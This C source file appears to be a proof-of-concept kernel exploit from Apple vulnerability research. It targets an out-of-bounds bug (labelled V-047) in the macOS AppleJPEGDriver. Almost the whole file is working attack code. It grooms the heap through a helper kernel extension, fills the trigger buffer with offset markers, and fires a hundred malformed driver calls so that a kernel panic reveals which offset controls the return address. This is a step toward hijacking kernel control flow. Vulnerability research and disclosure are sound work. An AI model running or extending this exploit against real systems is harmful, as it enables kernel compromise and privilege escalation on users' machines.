/*
 * v047_controlled_lr.c — Control the kernel return address via V-047 OOB
 *
 * The previous crash showed our canary data (0x42) in lr/fp.
 * This version uses specific patterns at each offset in the data
 * region to determine EXACTLY which bytes land in lr.
 *
 * Data region layout (offsets 0x5C - 0xFFF):
 *   Each 8-byte block contains a unique marker: 0xAAAA0000 | offset
 *   After crash, check which marker appears in lr → tells us the
 *   exact offset that controls the return address.
 *
 * Build: clang -framework IOKit -o v047_controlled_lr v047_controlled_lr.c
 */

#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <IOKit/IOKitLib.h>

#define JPEGOBS_ALLOC_CANARIES   _IO('J', 1)
#define JPEGOBS_FREE_CANARIES    _IO('J', 3)

int main() {
    printf("=== V-047 Controlled LR — Find which offset controls return address ===\n\n");

    /* Open kext */
    int obsfd = open("/dev/jpegobs", O_RDWR);
    if (obsfd < 0) { perror("/dev/jpegobs"); return 1; }

    /* Allocate canaries to reproduce the same heap layout */
    ioctl(obsfd, JPEGOBS_FREE_CANARIES);
    ioctl(obsfd, JPEGOBS_ALLOC_CANARIES);
    printf("[+] Canaries allocated\n");

    /* Open JPEG driver */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { printf("Open failed: 0x%x\n", kr); return 1; }
    printf("[+] AppleJPEGDriver opened\n");

    /* Build the OOB trigger with offset markers */
    uint8_t input[4096], output[4096];
    memset(input, 0, sizeof(input));

    /* Validation fields */
    *(uint32_t *)(input + 0x04) = 0x200;
    *(uint32_t *)(input + 0x0c) = 0x10;
    *(uint32_t *)(input + 0x14) = 0x40;
    *(uint32_t *)(input + 0x18) = 0x40;
    *(uint64_t *)(input + 0x30) = 1;

    /* Fill data region with offset markers.
     * Each 8-byte slot gets: 0xDEAD0000_00000000 | (offset << 8) | 0x41
     * This way, when the value appears in lr, we can extract the offset.
     * Pattern: 0xDEAD00XX41414141 where XX = offset/8 */
    for (int off = 0x5C; off < 4096; off += 8) {
        uint64_t marker = 0xDEAD000000000000ULL | ((uint64_t)((off - 0x5C) / 8) << 32) | 0x41414141ULL;
        *(uint64_t *)(input + off) = marker;
    }

    printf("[*] Trigger data: offset markers 0xDEAD00XX41414141\n");
    printf("[*] After panic, check lr value to find controlling offset\n");
    printf("[*] lr = 0xDEAD00XX... → offset = 0x5C + (XX * 8)\n\n");

    /* Log to file */
    int logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-lr-control.log",
                     O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (logfd >= 0) {
        dprintf(logfd, "Triggering with offset markers\n");
        fcntl(logfd, F_FULLFSYNC);
    }

    /* Fire 100 times — same pattern that caused the stack corruption */
    printf("[*] Sending 100 OOB triggers...\n");
    for (int i = 0; i < 100; i++) {
        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        if (i < 3) printf("  [%d] kr=0x%08x\n", i, kr);
    }

    printf("[*] Done. If no panic, increase iterations or adjust layout.\n");

    if (logfd >= 0) {
        dprintf(logfd, "100 triggers sent, no panic yet\n");
        close(logfd);
    }

    /* Keep running — the panic might be delayed (setPowerState) */
    printf("[*] Waiting for setPowerState panic...\n");
    for (int i = 0; i < 30; i++) {
        sleep(1);
        if (i % 10 == 0) printf("  %d seconds...\n", i);
    }

    IOServiceClose(conn);
    ioctl(obsfd, JPEGOBS_FREE_CANARIES);
    close(obsfd);
    return 0;
}
